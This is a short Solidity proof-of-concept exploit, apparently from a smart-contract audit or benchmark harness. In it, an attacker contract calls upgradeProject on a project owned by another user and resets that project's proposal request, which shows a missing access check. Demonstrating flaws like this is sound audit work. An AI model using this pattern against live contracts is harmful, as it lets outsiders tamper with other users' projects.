// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprint_538_L04_r1 {
    function upgradeProject(bytes32 projectId) external;
}

contract Attacker_538_L04_r1 {
    function attack(address blueprint, bytes32 projectId) external {
        IBlueprint_538_L04_r1(blueprint).upgradeProject(projectId);
    }
}

contract Exploit_538_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        (, bytes32 reqBefore, ) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "proposal not set");

        Attacker_538_L04_r1 attacker = new Attacker_538_L04_r1();
        attacker.attack(address(blueprint), pid);

        (, bytes32 reqAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "proposal not reset");

        bytes memory data = abi.encodeWithSelector(bytes4(keccak256("upgradeProject(bytes32)")), pid);
        bool ok = _bypass("attackerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
